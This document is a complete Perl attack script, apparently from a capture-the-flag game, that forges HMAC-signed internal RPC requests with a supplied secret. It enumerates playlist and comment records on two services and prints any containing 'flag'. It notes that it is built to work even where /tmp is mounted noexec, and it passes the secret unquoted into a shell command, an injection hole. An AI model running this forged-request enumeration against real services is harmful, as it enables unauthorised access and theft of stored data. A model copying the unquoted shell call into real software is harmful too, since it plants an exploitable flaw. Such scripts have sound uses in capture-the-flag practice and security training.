#!/usr/bin/env perl
# Internal-RPC flag dumper (runs as an interpreted script, so it works
# even when /tmp is mounted noexec). HMAC-SHA256 via the openssl CLI.
#
# Usage: rpc_dump.pl <playlist_host> <playlist_port> <comment_host> <comment_port> <secret>
use strict;
use warnings;
use IO::Socket::INET;

my ($phost, $pport, $chost, $cport, $secret) = @ARGV;
die "usage: $0 phost pport chost cport secret\n" unless defined $cport;
my $MACF = "/tmp/.rpc_mac";

sub hmac {
    my ($data) = @_;
    open(my $f, ">", $MACF) or die "mac tmp: $!";
    binmode $f;
    print $f $data;
    close $f;
    my $out = `openssl dgst -sha256 -mac HMAC -macopt key:$secret -binary $MACF 2>/dev/null`;
    return $out;
}

sub rpc {
    my ($host, $port, $svc, $op, $payload) = @_;
    my $plen   = length($payload);
    my $hdr24  = pack("VvvvvVQ<", 0x41443150, 1, $svc, $op, 0, $plen, 1);
    my $mac    = hmac($hdr24 . $payload);
    my $frame  = $hdr24 . $mac . $payload;
    my $s = IO::Socket::INET->new(PeerAddr => $host, PeerPort => $port, Proto => "tcp", Timeout => 5)
        or return undef;
    binmode $s;
    syswrite($s, $frame);
    my $hdr = "";
    while (length($hdr) < 56) {
        my $r = sysread($s, my $buf, 56 - length($hdr));
        last unless $r;
        $hdr .= $buf;
    }
    return undef if length($hdr) < 56;
    my ($magic, $ver, $rsvc, $rop, $flags, $rlen, $rid) = unpack("VvvvvVQ<", $hdr);
    my $resp = "";
    while (length($resp) < $rlen) {
        my $r = sysread($s, my $buf, $rlen - length($resp));
        last unless $r;
        $resp .= $buf;
    }
    close $s;
    return $resp;
}

my $clean = sub { my ($s) = @_; $s =~ s/\x00.*//s; return $s; };

# Enumerate playlist ids directly (works on every version; LIST_ACTIVITY
# only exists from v2).
my $max = 600;
for my $pid (1 .. $max) {
    my $v = rpc($phost, $pport, 3, 3, pack("Q<Q<", 0, $pid));
    if (defined $v && length($v) >= 1 && ord(substr($v, 0, 1)) == 0) {
        my $title = $clean->(substr($v, 9, 64));
        my $desc  = $clean->(substr($v, 9 + 64, 512));
        print "[playlist $pid] $desc\n" if $desc =~ /flag/i;
    }
    my $c = rpc($chost, $cport, 4, 2, pack("Q<Q<", 0, $pid));
    if (defined $c && length($c) >= 3) {
        my $cc  = unpack("v", substr($c, 1, 2));
        my $off = 3;
        for my $j (1 .. $cc) {
            last if $off + 272 > length($c);
            my $body = $clean->(substr($c, $off + 16, 256));
            print "[comment $pid] $body\n" if $body =~ /flag/i;
            $off += 272;
        }
    }
}
